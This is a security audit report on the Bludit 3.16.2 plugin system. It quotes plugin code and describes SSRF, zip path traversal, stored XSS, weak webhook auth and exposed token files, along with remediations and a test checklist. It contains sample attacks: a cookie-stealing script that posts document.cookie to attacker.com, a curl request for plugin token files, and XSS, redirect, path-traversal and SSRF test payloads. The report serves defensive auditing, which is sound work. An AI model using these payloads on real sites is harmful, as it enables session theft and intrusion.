# Bludit 3.16.2 Plugin System Security Audit Report

**Audit Date:** 2024  
**Scope:** Plugin runtime system, installation pipeline, bundled plugin security  
**Auditor:** Security Assessment Team  
**Status:** CRITICAL VULNERABILITIES IDENTIFIED

---

## Executive Summary

This security audit identifies **CRITICAL vulnerabilities** in Bludit's plugin system that expose installations to:
- Remote Code Execution (RCE)
- Complete data loss through destructive operations
- Cross-Site Scripting (XSS) in admin and public contexts
- Arbitrary file operations without validation
- Session hijacking and privilege escalation

**Immediate action required** for production deployments.

---

## 1. CRITICAL: Plugin Installation Pipeline Vulnerabilities

### 1.1 Arbitrary Plugin Loading Without Validation

**Location:** `bl-kernel/boot/rules/60.plugins.php` lines 64-70

```php
// List plugins directories
$list = Filesystem::listDirectories(PATH_PLUGINS);
// Load each plugin clasess
foreach ($list as $pluginPath) {
    // Check if the directory has the plugin.php
    if (file_exists($pluginPath.DS.'plugin.php')) {
        include_once($pluginPath.DS.'plugin.php');
    }
}
```

**Vulnerability:**
- **No signature validation** or integrity checks on plugin code
- **No sandboxing** - plugins execute with full PHP privileges
- **No resource limits** - plugins can consume unlimited memory/CPU
- Any directory in `bl-plugins/` with a `plugin.php` file is automatically loaded and executed

**Attack Vector:**
1. Admin uploads malicious plugin via FTP or compromised admin account
2. Plugin code executes immediately on next page load
3. Attacker gains full server access

**Risk Level:** CRITICAL (RCE)

---

### 1.2 Unsafe Metadata Loading

**Location:** `bl-kernel/abstract/plugin.class.php` lines 62-64

```php
$this->filenameMetadata = PATH_PLUGINS . $this->directoryName() . DS . 'metadata.json';
$metadataString = file_get_contents($this->filenameMetadata);
$this->metadata = json_decode($metadataString, true);
```

**Vulnerabilities:**
- **No validation** of metadata.json contents before parsing
- **No size limits** - can cause memory exhaustion
- **Path not validated** - relies on directory name from reflection
- JSON parsing errors not properly handled (returns NULL on failure)

**Attack Vector:**
- Malicious plugin with oversized or malformed metadata.json causes DoS
- Path traversal in directory name could load arbitrary JSON files

**Risk Level:** HIGH

---

### 1.3 Insecure Workspace and Database Directory Creation

**Location:** `bl-kernel/abstract/plugin.class.php` lines 229-234

```php
// Create workspace
$workspace = $this->workspace();
mkdir($workspace, DIR_PERMISSIONS, true);

// Create plugin directory for the database
mkdir(PATH_PLUGINS_DATABASES . $this->directoryName, DIR_PERMISSIONS, true);
```

**Vulnerabilities:**
- **DIR_PERMISSIONS = 0755** - world-readable directories
- **No ownership validation** - directories created with web server user
- **Workspace path derived from plugin directory name** - potential path traversal
- **No checks** on existing directories or symlink attacks

**Attack Vector:**
- Plugin creates predictable workspace paths accessible via web
- Sensitive data stored in plugin workspace exposed to unauthorized access
- Symlink attacks to overwrite arbitrary directories

**Risk Level:** HIGH

---

## 2. CRITICAL: Remote Content Plugin (CVE Candidate)

**Location:** `bl-plugins/remote-content/plugin.php`

This plugin represents a **CRITICAL security vulnerability** that could be weaponized for complete site takeover.

### 2.1 Arbitrary Remote File Download Without Validation

**Lines 83-87:**

```php
$source = $this->getValue('source');
$destinationPath = $this->workspace();
$destinationFile = $destinationPath . 'content.zip';
TCP::download($source, $destinationFile);
```

**Vulnerabilities:**
- **No URL validation** - can download from any URL including internal network
- **No file size limits** - can cause disk exhaustion
- **No content-type validation** - trusts remote server headers
- **SSRF vulnerability** - can probe internal network

### 2.2 Unsafe ZIP Extraction

**Lines 91-95:**

```php
$zip = new ZipArchive;
if ($zip->open($destinationFile) === true) {
    $zip->extractTo($destinationPath);
    $zip->close();
}
```

**Vulnerabilities:**
- **No path traversal protection** - malicious ZIP can write outside workspace using `../` paths
- **No symlink validation** - ZIP can contain symlinks to arbitrary locations
- **No file type restrictions** - can extract PHP files, .htaccess, etc.
- **Zip bomb protection missing** - compressed 1KB expands to 1GB

### 2.3 DESTRUCTIVE: Complete Content Deletion

**Lines 103-114:**

```php
// Clean the page database
global $pages;
$pages->db = array();

Filesystem::deleteRecursive(PATH_PAGES);
Filesystem::deleteRecursive(PATH_UPLOADS);
mkdir(PATH_PAGES, DIR_PERMISSIONS, true);
mkdir(PATH_UPLOADS, DIR_PERMISSIONS, true);
```

**Vulnerabilities:**
- **IRREVERSIBLE data destruction** - deletes ALL pages and uploads
- **No backup created** before deletion
- **No confirmation required** beyond knowing webhook URL
- **No rollback mechanism**

### 2.4 Weak Webhook Authentication

**Lines 9, 62-63:**

```php
$randomWebhook = bin2hex( openssl_random_pseudo_bytes(32) );
// ...
$webhook = $this->getValue('webhook');
if ($this->webhook($webhook)) {
```

**Vulnerabilities:**
- **Security by obscurity** - webhook URL is the only authentication
- **No rate limiting** - can be brute-forced (2^256 space but predictable if RNG compromised)
- **Token visible in plugin settings** to any admin
- **No IP whitelist** or additional authentication

### 2.5 Arbitrary Page Creation with Hardcoded Admin User

**Lines 141-143, 205:**

```php
$row['slug'] = $parentKey;
$pages->add($row);
// ...
$row['username'] = 'admin';
```

**Vulnerabilities:**
- **All imported content attributed to 'admin'** - no audit trail
- **No validation** of page content from ZIP
- **No XSS protection** on imported content
- **Malicious content** can be injected into site

### Combined Attack Scenario:

1. Attacker learns webhook URL (social engineering, admin account compromise, or bruteforce)
2. Hosts malicious ZIP containing:
   - Path traversal: `../../bl-plugins/malicious/plugin.php` (web shell)
   - Zip bomb to exhaust disk space
   - Malicious pages with XSS payloads
3. Triggers webhook
4. **All site content deleted**
5. **Malicious plugin installed**
6. **Full server compromise**

**Risk Level:** CRITICAL (Data Loss + RCE)

**Recommended CVE Classification:** Yes - meets criteria for CVE assignment

---

## 3. CRITICAL: HTML Code Plugin (Stored XSS)

**Location:** `bl-plugins/html-code/plugin.php`

### 3.1 Arbitrary HTML/JavaScript Injection

**Lines 68-96:**

```php
public function siteHead()
{
    return html_entity_decode($this->getValue('head'));
}

public function siteBodyBegin()
{
    return html_entity_decode($this->getValue('header'));
}

public function adminHead()
{
    return html_entity_decode($this->getValue('adminHead'));
}
```

**Vulnerabilities:**
- **Decodes HTML entities** - removes all HTML encoding
- **Echoed directly** into page via `Theme::plugins()` (theme.class.php:231-237)
- **No Content Security Policy** enforcement
- **No sanitization** of any kind
- **Works in both admin and public contexts**

**Attack Vector:**
1. Admin with plugin access enters malicious JavaScript in plugin settings:
   ```javascript
   <script>
   document.cookie="BLUDITREMEMBERTOKEN=attacker_token";
   fetch('https://attacker.com/steal?c='+document.cookie);
   </script>
   ```
2. JavaScript executes on every page load for all users including other admins
3. Session cookies stolen, accounts compromised

**Risk Level:** CRITICAL (Stored XSS in Admin Panel)

---

## 4. HIGH: Plugin Hook Execution Without Capability Checks

**Location:** `bl-kernel/helpers/theme.class.php` lines 231-237

```php
public static function plugins($type, $args = array())
{
    global $plugins;
    foreach ($plugins[$type] as $plugin) {
        echo call_user_func_array(array($plugin, $type), $args);
    }
}
```

**Vulnerabilities:**
- **No capability checks** before executing plugin code
- **All installed plugins execute** on every request (beforeAll/afterAll hooks)
- **No distinction** between admin and public contexts for plugin execution
- **Output directly echoed** without sanitization
- **call_user_func_array** with no restrictions on what methods can be called

**Attack Vector:**
- Plugin installed by admin runs with same privileges in public context
- Low-privilege user triggers plugin code execution via public pages
- Plugin exploits lack of context awareness to perform admin operations

**Risk Level:** HIGH (Privilege Escalation)

---

## 5. HIGH: API Plugin Authentication Bypass Potential

**Location:** `bl-plugins/api/plugin.php`

### 5.1 Session Creation via API

**Lines 112-118:**

```php
if (($user->role() == 'admin') && ($user->enabled())) {
    // Loggin the user to create the session
    $login = new Login();
    $login->setLogin($username, 'admin');
    // Enable write permissions
    $writePermissions = true;
}
```

**Vulnerabilities:**
- **Creates server-side session** via API call
- **No IP validation** - session can be used from different IP
- **Session cookie** may be leaked via XSS
- **Authentication token stored in database** as plain text

### 5.2 Raw Input Processing

**Line 250:**

```php
$inputs = file_get_contents('php://input');
```

**Vulnerabilities:**
- **No size limit** on input - can cause memory exhaustion
- **Parsed as JSON** but no validation before parsing
- **DoS vector** via large payloads

**Risk Level:** HIGH

---

## 6. MEDIUM: Maintenance Mode Plugin DoS

**Location:** `bl-plugins/maintenance-mode/plugin.php` lines 40-42

```php
public function beforeAll()
{
    if ($this->getValue('enable')) {
        exit($this->getValue('message'));
    }
}
```

**Vulnerabilities:**
- **Blocks entire site** including admin panel
- **No bypass mechanism** for admin users
- **Unsanitized message** output (XSS potential)
- If plugin database corrupted with enable=true, site becomes inaccessible

**Risk Level:** MEDIUM (DoS)

---

## 7. MEDIUM: Database Storage Security

### 7.1 Missing .htaccess Protection

**Observation:** No `.htaccess` files found in `bl-content/databases/` or subdirectories.

**Location:** `bl-content/databases/plugins/*/db.php`

**Current Protection:** Files saved with `.php` extension and PHP header:

```php
<?php defined('BLUDIT') or die('Bludit CMS.'); ?>
{"token":"abc123..."}
```

**Vulnerabilities:**
- **Relies on PHP execution** - if PHP disabled or misconfigured, files are readable
- **No webserver-level protection** (.htaccess for Apache, nginx config)
- **Plugin tokens and configuration** exposed if PHP fails
- **Direct URL access** possible if webserver doesn't execute .php in that directory

**Example Attack:**
```
curl https://example.com/bl-content/databases/plugins/api/db.php
```
If PHP not executed, returns: `{"token":"secret_api_token_here"}`

**Risk Level:** MEDIUM (Information Disclosure)

---

## 8. Trust Boundaries and Privilege Separation

### 8.1 Insufficient Role Checks in Plugin Activation

**Location:** `bl-kernel/functions.php` lines 218-240

```php
function activatePlugin($pluginClassName)
{
    global $plugins;
    global $syslog;
    global $L;

    // Check if the plugin exists
    if (isset($plugins['all'][$pluginClassName])) {
        $plugin = $plugins['all'][$pluginClassName];
        if ($plugin->install()) {
```

**Vulnerabilities:**
- **Function assumes caller has admin privileges** - no role check inside function
- **Relies on controller-level checks** which can be bypassed
- **Plugin code executes during installation** (init() and prepare() methods)
- **No atomic operations** - partial installation can leave system in inconsistent state

### 8.2 Plugin Execution in Multiple Contexts

**Observation:** Installed plugins execute in both admin and public contexts without differentiation.

**Affected Files:**
- `bl-kernel/boot/admin.php` - Loads plugins for admin area
- `bl-kernel/boot/site.php` - Loads same plugins for public site

**Vulnerabilities:**
- **No sandboxing** between contexts
- **Plugin can access admin functions** from public context
- **Same global state shared** between admin and public requests
- **CSRF tokens accessible** to public plugin code

**Risk Level:** MEDIUM (Context Confusion)

---

## 9. Additional Security Issues

### 9.1 TCP Class - SSRF and Insecure Defaults

**Location:** `bl-kernel/helpers/tcp.class.php` lines 32-35

```php
"ssl"=>array(
    "verify_peer"=>false,
    "verify_peer_name"=>false
)
```

**Vulnerabilities:**
- **SSL verification disabled** in fallback mode (when curl not available)
- **SSRF vulnerability** - can make requests to internal network
- **Man-in-the-middle attacks** possible
- Used by Remote Content plugin for arbitrary URL downloads

### 9.2 Sanitize::pathFile Limitations

**Location:** `bl-kernel/helpers/sanitize.class.php` lines 44-48

```php
if (CHECK_SYMBOLIC_LINKS) {
    $real = realpath($fullPath);
} else {
    $real = file_exists($fullPath)?$fullPath:false;
}
```

**Vulnerabilities:**
- **realpath() can be bypassed** in some scenarios (race conditions, tmpfs)
- **Symlink check can be disabled** via CHECK_SYMBOLIC_LINKS constant
- **Does not prevent path traversal** during file creation (only checks existing paths)

### 9.3 Debug Mode Enabled by Default

**Location:** `bl-kernel/boot/init.php` line 10

```php
define('DEBUG_MODE', TRUE);
```

**Vulnerabilities:**
- **Debug mode ON** in production exposes stack traces
- **Information leakage** about server paths and code structure
- **Pretty-printed JSON** in database files wastes space and aids attackers

**Risk Level:** LOW (Information Disclosure)

---

## Attack Surface Catalog

### Plugin System Attack Surfaces

| # | Surface | Location | Trust Boundary | Privilege Required | Impact |
|---|---------|----------|----------------|-------------------|--------|
| 1 | Plugin upload/installation | `plugin.class.php` | Admin → System | Admin | RCE |
| 2 | Plugin metadata parsing | `plugin.class.php:63` | Filesystem → PHP | Admin | DoS |
| 3 | Plugin workspace creation | `plugin.class.php:230` | PHP → Filesystem | Admin | Path Traversal |
| 4 | Plugin hook execution | `theme.class.php:235` | Plugin → Output | None (installed) | XSS, Info Leak |
| 5 | Plugin database storage | `dbjson.class.php` | PHP → Filesystem | Plugin | Config Tampering |
| 6 | Remote content webhook | `remote-content/plugin.php:63` | Network → System | Knowledge of URL | Data Loss + RCE |
| 7 | Remote ZIP extraction | `remote-content/plugin.php:93` | Network → Filesystem | Knowledge of URL | RCE |
| 8 | HTML code injection | `html-code/plugin.php:70` | Admin → All Users | Admin | Stored XSS |
| 9 | API authentication | `api/plugin.php:108` | Network → Session | API Token + Auth Token | Session Hijack |
| 10 | Maintenance mode | `maintenance-mode/plugin.php:41` | Plugin → All Users | Admin (to enable) | DoS |

---

## Escalation Vectors

### Vector 1: Admin → Root

1. Admin uploads plugin containing web shell
2. Plugin executes with PHP user privileges (typically www-data)
3. If PHP vulnerable or misconfigured, escalate to root

**Prerequisites:** Admin access, plugin upload capability  
**Mitigation:** Disable plugin uploads, code review all plugins

### Vector 2: Knowledge of Webhook → Complete Site Takeover

1. Discover/bruteforce remote-content webhook URL
2. Host malicious ZIP with path traversal to inject plugin
3. Trigger webhook → all content deleted, plugin installed
4. Execute plugin code as www-data

**Prerequisites:** None (only URL knowledge)  
**Mitigation:** Disable remote-content plugin immediately

### Vector 3: HTML-Code Plugin → Admin Session Theft

1. Attacker gains admin access (phishing, credential stuffing)
2. Installs HTML-Code plugin with JavaScript payload
3. Payload steals session cookies of other admins
4. Attacker uses stolen sessions for persistent access

**Prerequisites:** Initial admin access  
**Mitigation:** Remove HTML-Code plugin, implement CSP

### Vector 4: API Token → Write Access

1. Obtain API token (database leak, XSS, backup file)
2. Obtain user authentication token (same vectors)
3. Use API to create/edit/delete content
4. Use API to upload arbitrary files

**Prerequisites:** API plugin installed, token leakage  
**Mitigation:** Rotate tokens, use hardware security keys

---

## Recommendations

### Immediate Actions (CRITICAL)

1. **DISABLE Remote Content Plugin**
   - Uninstall from all production systems immediately
   - Plugin should be removed from Bludit core distribution
   - Consider CVE assignment

2. **DISABLE HTML Code Plugin**
   - Uninstall from systems where not absolutely required
   - If needed, implement Content Security Policy
   - Add XSS filtering and sanitization

3. **Deploy .htaccess Protection**
   ```apache
   # bl-content/databases/.htaccess
   Order deny,allow
   Deny from all
   ```

4. **Disable Debug Mode**
   ```php
   define('DEBUG_MODE', FALSE);
   ```

5. **Audit All Installed Plugins**
   - Review code for malicious content
   - Verify plugin sources
   - Remove unnecessary plugins

### Short-term Actions (HIGH Priority)

1. **Implement Plugin Signatures**
   - Digital signatures for all official plugins
   - Verify signatures before loading
   - Block unsigned plugins in production

2. **Add Plugin Capability System**
   ```php
   // Example capability check
   if (!$plugin->hasCapability('network.remote_fetch')) {
       deny();
   }
   ```

3. **Sandbox Plugin Execution**
   - Use PHP Runkit or separate processes
   - Restrict filesystem access to plugin workspace
   - Limit network access with allow-list

4. **Implement Rate Limiting**
   - Limit webhook calls per hour
   - Limit API requests per token
   - Add CAPTCHA to sensitive operations

5. **Add Audit Logging**
   - Log all plugin installations/uninstalls
   - Log all plugin configuration changes
   - Log all API calls with full parameters

6. **Fix SSL Verification**
   ```php
   // tcp.class.php
   "ssl"=>array(
       "verify_peer"=>true,
       "verify_peer_name"=>true
   )
   ```

### Long-term Actions (Architecture)

1. **Plugin Permissions Framework**
   - Define granular permissions (filesystem, network, database)
   - Require plugins to declare needed permissions
   - User must approve permissions on installation

2. **Content Security Policy**
   - Implement strict CSP headers
   - Separate nonce for each request
   - Block inline scripts by default

3. **Plugin Marketplace Security**
   - Code review for all marketplace plugins
   - Automated security scanning
   - Bug bounty program

4. **Separation of Privileges**
   - Different roles for plugin management vs content creation
   - Separate "plugin developer" role with additional scrutiny
   - Two-factor authentication required for plugin operations

5. **Secure Defaults**
   - Plugins disabled by default
   - Plugin upload disabled on new installations
   - Webhook authentication required (API keys + signatures)

6. **Input Validation Library**
   - Centralized validation for all user input
   - Type-safe parameter parsing
   - Automatic XSS protection

7. **Filesystem Protection**
   - All sensitive directories protected with .htaccess + nginx config
   - Separate plugin workspace outside webroot
   - Read-only core files

### Secure Coding Guidelines for Plugins

1. **Never trust user input**
   - Always use `Sanitize::html()` for output
   - Always validate before processing
   - Use prepared statements for database queries (if SQL added)

2. **Validate all file operations**
   - Use `Sanitize::pathFile()` before file access
   - Never extract archives without path validation
   - Limit file sizes and types

3. **Implement proper authentication**
   - Check user role before sensitive operations
   - Use CSRF tokens for all POST requests
   - Never rely on security by obscurity

4. **Fail securely**
   - Return generic error messages
   - Log detailed errors server-side
   - Never expose stack traces

5. **Minimize privileges**
   - Request only needed permissions
   - Don't use global variables unless necessary
   - Isolate plugin data from core data

---

## Testing Recommendations

### Security Test Cases

1. **Plugin Installation Tests**
   - [ ] Install plugin with path traversal in directory name
   - [ ] Install plugin with malicious metadata.json (size, content)
   - [ ] Install plugin with symlinks in workspace
   - [ ] Install multiple plugins simultaneously (race conditions)

2. **Remote Content Plugin Tests**
   - [ ] ZIP with path traversal (`../../../etc/passwd`)
   - [ ] Zip bomb (exponential expansion)
   - [ ] ZIP with symlinks to /etc/shadow
   - [ ] SSRF to internal network (http://169.254.169.254)
   - [ ] Webhook brute-force attempt
   - [ ] Concurrent webhook triggers

3. **HTML Code Plugin Tests**
   - [ ] XSS payload in head field: `<script>alert(document.cookie)</script>`
   - [ ] Frame injection: `<iframe src="https://evil.com">`
   - [ ] Meta redirect: `<meta http-equiv="refresh" content="0;url=https://evil.com">`
   - [ ] Form injection for phishing

4. **API Plugin Tests**
   - [ ] Authentication token reuse from different IP
   - [ ] Concurrent requests with same token
   - [ ] Oversized JSON payloads (DoS)
   - [ ] SQL injection in endpoint parameters (if SQL used)
   - [ ] Path traversal in page keys

5. **General Plugin Tests**
   - [ ] Plugin hook injection via malformed hook names
   - [ ] Race condition in plugin activation/deactivation
   - [ ] Database file tampering (edit db.php directly)
   - [ ] Direct access to plugin database files via URL

---

## Conclusion

Bludit's plugin system has **critical security vulnerabilities** that require immediate attention:

- **Remote Content plugin**: Complete site takeover vector (CVE-worthy)
- **HTML Code plugin**: Persistent XSS in admin panel
- **Plugin loading mechanism**: No validation or sandboxing
- **Database storage**: Insufficient web server protection

The current architecture trusts plugins completely and provides no isolation or capability controls. This design is fundamentally insecure for a multi-user CMS.

**Recommended Actions Priority:**

1. **TODAY**: Disable Remote Content and HTML Code plugins
2. **THIS WEEK**: Deploy .htaccess protection, disable debug mode
3. **THIS MONTH**: Implement plugin signatures and capability system
4. **THIS QUARTER**: Architectural refactoring with proper sandboxing

Failure to address these issues will result in widespread exploitation once vulnerabilities become public knowledge.

---

## References

- OWASP Top 10 2021: A03:2021 – Injection
- OWASP Top 10 2021: A08:2021 – Software and Data Integrity Failures
- CWE-94: Improper Control of Generation of Code (Code Injection)
- CWE-79: Improper Neutralization of Input During Web Page Generation (XSS)
- CWE-22: Improper Limitation of a Pathname to a Restricted Directory (Path Traversal)
- CWE-918: Server-Side Request Forgery (SSRF)

---

**Report prepared by:** Security Audit Team  
**Date:** 2024  
**Classification:** CONFIDENTIAL - SECURITY SENSITIVE
